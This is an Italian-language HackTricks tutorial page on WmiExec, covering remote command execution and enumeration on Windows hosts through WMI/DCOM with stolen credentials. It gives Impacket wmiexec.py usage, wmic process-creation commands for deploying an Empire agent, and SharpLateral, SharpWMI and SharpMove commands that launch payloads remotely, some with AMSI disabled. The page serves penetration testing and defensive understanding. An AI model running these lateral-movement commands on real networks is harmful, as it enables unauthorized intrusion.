# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Come funziona: spiegazione

È possibile avviare processi sugli host di cui si conoscono il nome utente e la password oppure l’hash, tramite WMI. Wmiexec esegue i comandi usando WMI, offrendo un’esperienza simile a una shell semi-interattiva.

**dcomexec.py:** usando diversi endpoint DCOM, questo script offre una shell semi-interattiva simile a `wmiexec.py`. Il valore selezionato per `-object` determina l’endpoint; tra gli oggetti supportati figurano `MMC20.Application`, `ShellWindows` e `ShellBrowserWindow`, e quest’ultimo implementa la tecnica Shell Browser Window evidenziata nella guida originale.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Recupero dell’output WMI di Impacket

`wmiexec.py` chiama `Win32_Process.Create` tramite DCOM/WMI usando l’account amministratore fornito. Per impostazione predefinita, reindirizza stdout e stderr a un file temporaneo il cui nome inizia con `__`, seguito da un timestamp, nella condivisione `ADMIN$` del sistema di destinazione; lo legge tramite SMB e poi lo elimina. Il recupero dell’output richiede quindi l’accesso DCOM, oltre a una condivisione su cui il processo remoto possa scrivere e da cui sia possibile leggere tramite SMB. L’opzione `-share` seleziona un’altra condivisione per l’output; `-nooutput` esegue i comandi senza creare una connessione SMB né recuperare l’output.<sup>[[4]](#references)</sup>

Un file `__` rilevato in `ADMIN$` potrebbe quindi essere un artefatto temporaneo contenente i risultati di un comando, anziché un eseguibile predisposto.<sup>[[4]](#references)[[5]](#references)</sup> Nel caso segnalato è stato usato separatamente [valori del Registro di Windows per la preparazione e il recupero](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) dei comandi eseguiti tramite DCOM/CIM; non si tratta del percorso SMB predefinito usato da `wmiexec.py` per l’output.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Concetti fondamentali di WMI

### <span class="translation-source-anchor" id="namespace"></span>Spazio dei nomi

Organizzato in una gerarchia simile a quella delle directory, il contenitore di primo livello di WMI è \root, sotto il quale sono disposte altre directory, chiamate spazi dei nomi.<sup>[[1]](#references)</sup>
Comandi per elencare gli spazi dei nomi:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

È possibile elencare le classi all’interno di uno spazio dei nomi usando:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Classi**

Conoscere il nome di una classe WMI, ad esempio win32_process, e lo spazio dei nomi in cui si trova è fondamentale per qualsiasi operazione WMI.
Comandi per elencare le classi il cui nome inizia con `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Invocazione di una classe:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Metodi

È possibile eseguire i metodi, ovvero una o più funzioni eseguibili delle classi WMI.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Enumerazione WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Stato del servizio WMI

Comandi per verificare se il servizio WMI è operativo:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Informazioni su sistema e processi

Raccolta di informazioni sul sistema e sui processi tramite WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Per gli aggressori, WMI è un potente strumento per enumerare dati sensibili su sistemi o domini.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

È possibile eseguire query WMI da remoto per ottenere informazioni specifiche, come gli amministratori locali o gli utenti connessi, costruendo attentamente i comandi.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Query WMI manuali da remoto**

È possibile identificare in modo furtivo gli amministratori locali di un computer remoto e gli utenti connessi tramite query WMI specifiche. Anche `wmic` supporta la lettura da un file di testo per eseguire comandi simultaneamente su più nodi.<sup>[[1]](#references)</sup>

Per eseguire da remoto un processo tramite WMI, ad esempio distribuire un agente Empire, si utilizza la seguente struttura di comando; l'esecuzione riuscita è indicata da un valore restituito pari a "0":<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Questo processo illustra la capacità di WMI di eseguire comandi da remoto e enumerare i sistemi, evidenziandone l'utilità sia per l'amministrazione di sistema sia per i test di penetrazione.

## <span class="translation-source-anchor" id="automatic-tools"></span>Strumenti automatici

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- È possibile usare anche **`wmiexec` di Impacket**.


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Usare le credenziali per compromettere macchine Windows - Parte 3 (WMI e WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Guida per principianti al toolkit Impacket, parte 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM colpisce le scuole europee](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
